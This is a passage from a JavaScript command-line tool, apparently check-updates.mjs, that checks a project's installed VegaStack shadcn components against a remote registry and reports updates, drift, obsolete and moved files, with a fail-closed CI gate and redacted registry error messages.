      latest: remote.get(name).meta.version,
      status: "new",
      note: `replaces ${replaces.sort().join(", ")}`,
      files: [],
      obsolete: [],
      moved: [],
      replacedBy: [],
      replaces: replaces.sort(),
    });
  const rank = {
    error: 0,
    update: 1,
    drift: 1,
    new: 1,
    current: 2,
    removed: 3,
  };
  rows.sort(
    (a, b) => rank[a.status] - rank[b.status] || a.name.localeCompare(b.name),
  );

  if (rows.length === 0) {
    // `--fail-on-update` is the CI drift gate. Exiting 0 here would make it FAIL OPEN: a project
    // whose components live outside the default path (any monorepo, any package-based layout, or a
    // wrong `--dir`) would get a permanently green gate that checked nothing at all. Zero components
    // under an explicit gate is a misconfiguration, not a clean bill of health — say so and fail.
    // Without the gate flag this stays informational and exits 0, since "no components yet" is a
    // legitimate state for a project mid-setup.
    const gateOnEmpty = opts.failOnUpdate === true;
    if (opts.json)
      console.log(
        JSON.stringify(
          {
            registry: idxUrl,
            checked: 0,
            updates: 0,
            items: [],
            obsolete: [],
            moved: [],
            ...(gateOnEmpty ? { error: "no-components-found" } : {}),
          },
          null,
          2,
        ),
      );
    else if (gateOnEmpty)
      console.error(
        `✗ no VegaStack components found in ${terminalText(dir)}, but --fail-on-update was set.\n` +
          `  A drift gate that scans nothing passes vacuously, so this is an error, not a pass.\n` +
          `  Point it at the right directory (\`--dir <path>\`) or drop --fail-on-update.`,
      );
    else
      console.log(
        `No VegaStack components found in ${terminalText(dir)}. (Add some with \`shadcn add @vegastack/<name>\`.)`,
      );
    return gateOnEmpty ? 1 : 0;
  }

  const obsolete = rows.flatMap((row) => row.obsolete).sort();
  const moved = rows
    .flatMap((row) =>
      row.moved.map(({ file, to }) => ({ file, from: row.name, to })),
    )
    .sort((a, b) => a.file.localeCompare(b.file));

  // A removed/renamed installed item is actionable drift too: silently treating it as current
  // leaves dead, unmaintained code in the consumer and defeats --fail-on-update. So is a copy left
  // behind by a shrunk item, one another item now ships, and a replacement not installed yet.
  const updates = rows.filter(
    (r) =>
      r.status === "update" ||
      r.status === "drift" ||
      r.status === "removed" ||
      r.status === "new" ||
      r.obsolete.length > 0 ||
      r.moved.length > 0,
  );
  const errors = rows.filter((r) => r.status === "error");

  if (opts.json) {
    console.log(
      JSON.stringify(
        {
          registry: idxUrl,
          checked: rows.length,
          updates: updates.length,
          errors: errors.length,
          items: rows,
          obsolete,
          moved,
        },
        null,
        2,
      ),
    );
    return errors.length ? 2 : opts.failOnUpdate && updates.length ? 1 : 0;
  }

  // human table
  const host = (() => {
    try {
      return (
        new URL(idxUrl).host +
        new URL(idxUrl).pathname.replace(/\/registry\.json$/, "")
      );
    } catch {
      return idxUrl;
    }
  })();
  console.log(
    `\nChecking ${rows.length} VegaStack component(s) against ${host} …\n`,
  );
  const nameW = Math.max(...rows.map((r) => r.name.length), 4);
  const GLYPH = {
    error: color.red("!"),
    update: color.yellow("⬆"),
    drift: color.yellow("≈"),
    current: color.green("✓"),
    removed: color.dim("?"),
    new: color.yellow("+"),
  };
  for (const r of rows) {
    const ver =
      r.status === "update"
        ? `${r.current} → ${r.latest ?? "?"}`
        : r.status === "drift" || r.status === "new"
          ? `→ ${r.latest ?? "?"}`
          : (r.current ?? r.latest ?? "—");
    const note =
      r.status === "error"
        ? color.red(
            terminalText(r.note ?? "registry item could not be checked"),
          )
        : r.status === "update"
          ? color.yellow("update available")
          : r.status === "drift"
            ? color.yellow(
                "differs from registry (update or local edits — review with --diff)",
              )
            : r.status === "new"
              ? color.yellow(`new: ${terminalText(r.note)} (install it)`)
              : r.status === "current"
                ? color.dim("up to date")
                : color.dim("not in registry (renamed/removed)");
    console.log(
      `  ${GLYPH[r.status]}  ${r.name.padEnd(nameW)}  ${String(ver).padEnd(16)}  ${note}`,
    );
  }
  for (const file of obsolete)
    console.log(
      color.yellow(
        `  obsolete  ${terminalText(file)}  (no registry item ships it any more; delete it)`,
      ),
    );
  for (const move of moved)
    console.log(
      color.yellow(
        `  moved     ${terminalText(move.file)}  ${move.from} → ${move.to} (install ${move.to})`,
      ),
    );
  console.log("");
  if (errors.length) {
    console.log(
      color.red(
        `${errors.length} registry item check(s) failed. No overwrite recommendation is safe until access/connectivity is restored.`,
      ),
    );
  } else if (updates.length) {
    const refreshable = updates.find(
      (row) =>
        row.status === "update" ||
        row.status === "drift" ||
        row.status === "new",
    );
    const removed = updates.filter((row) => row.status === "removed");
    console.log(color.bold(`${updates.length} actionable change(s) found.`));
    if (refreshable) {
      console.log("Review & apply registry updates (repeat per component):");
      console.log(
        `  npx shadcn@latest add @vegastack/${refreshable.name} --diff`,
      );
      console.log(
        `  npx shadcn@latest add @vegastack/${refreshable.name} --overwrite`,
      );
      console.log(
        color.dim(
          "\nNote: --overwrite replaces files; if you customized a component, git diff first.",
        ),
      );
    }
    if (removed.length) {
      console.log(
        color.yellow(
          `${removed.length} installed item(s) no longer exist in the registry; remove or migrate them deliberately.`,
        ),
      );
    }
  } else {
    console.log(color.green("Everything is up to date."));
  }

  return errors.length ? 2 : opts.failOnUpdate && updates.length ? 1 : 0;
}

/**
 * The registry index, for another read-only command (`owned-files`): the same config precedence,
 * `${ENV}` expansion, credential headers, trusted-origin and no-redirect rules as `check-updates`
 * itself. Throws an Error whose message is already terminal-safe and redacted.
 */
export async function fetchRegistryIndex({
  cwd,
  registry = null,
  componentsJson = null,
}) {
  missingEnv.clear();
  ENV = loadEnv(cwd);
  const { urlTemplate, headers } = resolveRegistry(
    { registry },
    componentsJson,
  );
  const url = indexUrl(urlTemplate);
  // Printed without userinfo: a `user:password@` URL is refused, and must not be echoed either.
  const shown = (() => {
    try {
      const u = new URL(url);
      u.username = "";
      u.password = "";
      return terminalText(u.href);
    } catch {
      return "the configured registry URL";
    }
  })();
  let res;
  try {
    res = await fetchRegistry(url, headers);
  } catch (err) {
    throw new Error(
      `could not reach the registry at ${shown}: ${terminalText(err.message)}`,
    );
  }
  if (!res.ok) {
    const hint = missingEnv.size
      ? ` (these auth env vars are unset: ${[...missingEnv].join(", ")})`
      : "";
    throw new Error(
      `registry index fetch failed: HTTP ${res.status} ${terminalText(res.statusText)} (${shown})${hint}`,
    );
  }
  let index;
  try {
    index = await res.json();
  } catch {
    // Never the parser's message: it quotes a truncated prefix of the body, which redaction of
    // whole secret values cannot catch.
    throw new Error(`registry index is not JSON (${shown})`);
  }
  if (!Array.isArray(index?.items))
    throw new Error("registry index has no items array");
  return { url: shown, items: index.items };
}

/**
 * Exit once stdout has drained: `process.exit()` right after a large `--json` print cuts a pipe
 * off at 64 KB (the reader gets truncated JSON).
 */
export function exitAfterFlush(code) {
  // Never resolves: an awaiting caller stops here until the process exits.
  return new Promise(() => process.stdout.write("", () => process.exit(code)));
}

export { terminalText, PROVENANCE_RE, ITEM_NAME_RE };

// standalone execution (so `node check-updates.mjs` works; the dispatcher imports main() instead)
if (
  import.meta.url === pathToFileURL(process.argv[1] ?? "").href ||
  basename(process.argv[1] ?? "") === "check-updates.mjs"
) {
  main(process.argv.slice(2)).then(exitAfterFlush);
}
